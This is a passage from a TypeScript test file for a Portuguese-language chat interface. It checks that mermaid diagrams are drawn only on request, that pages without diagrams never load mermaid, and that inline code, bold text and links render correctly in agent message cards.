    const el = render(<MessageBody body={`Dois:\n\n${fence(FLOW)}\n\n${fence(other)}`} />).container;
    await settle();
    expect(asked).toEqual([]);
    expect(Array.from(el.querySelectorAll(".code-card__code"), (code) => code.textContent)).toEqual([FLOW, other]);
    const [first] = within(el).getAllByRole("button", { name: "Ver diagrama" });
    await act(async () => fireEvent.click(first as HTMLElement));
    await settle();
    expect(asked).toEqual([FLOW]);
    expect(shown(el)).toContain(drawingOf(FLOW));
    expect(within(el).getAllByRole("button", { name: "Ver diagrama" })).toHaveLength(1);
    // Shown again (the message's row replaced), the drawing made is there at once.
    const again = render(<MessageBody body={fence(FLOW)} />).container;
    expect(shown(again)).toContain(drawingOf(FLOW));
    expect(within(again).queryByRole("button", { name: "Ver diagrama" })).toBeNull();
  });

  test("a page with no mermaid fence never loads mermaid", async () => {
    render(<Markdown source={"# Notas\n\nTexto.\n\n```ts\nconst a = 1;\n```\n\n- item"} />);
    render(<MessageBody body={"Oi **time**\n\n```\nflowchart LR\n  A --> B\n```"} />);
    await settle();
    expect(asked).toEqual([]);
    expect(document.querySelector("img")).toBeNull();
    // No code of mermaid's is in the app: only its bundle's address, which the frame loads when a diagram is drawn.
    const src = join(import.meta.dir, "..", "src");
    const imported = [...new Glob("**/*.{ts,tsx}").scanSync(src)].filter((f) =>
      /\bimport\b[^;]*?["']mermaid(?:\/[^"'?]*)?["']/.test(readFileSync(join(src, f), "utf8")),
    );
    expect(imported).toEqual([]);
  });
});

describe("an agent's words on a card", () => {
  test("code between backticks is one inline code look, bold stays bold; inside a control no link is drawn", () => {
    const { container } = render(
      <div>
        <p>{inlineWords("Rodei `bun test` e **passou**, veja https://example.com/run")}</p>
        <button type="button">{codeAndBold("Usar `pnpm` **agora** em https://example.com")}</button>
      </div>,
    );
    const [said, option] = [container.querySelector("p"), container.querySelector("button")] as HTMLElement[];
    expect(said?.querySelector("code.ac-inlinecode")?.textContent).toBe("bun test");
    expect(said?.querySelector("strong")?.textContent).toBe("passou");
    expect(said?.querySelector("a")?.getAttribute("href")).toBe("https://example.com/run");
    expect(option?.querySelector("code.ac-inlinecode")?.textContent).toBe("pnpm");
    expect(option?.querySelector("b")?.textContent).toBe("agora");
    expect(option?.querySelector("a")).toBeNull();
    expect(option?.textContent).toBe("Usar pnpm agora em https://example.com");
    // Words already drawn pass through as they are.
    expect(inlineWords(<i>já</i>)).toEqual(<i>já</i>);
  });
});
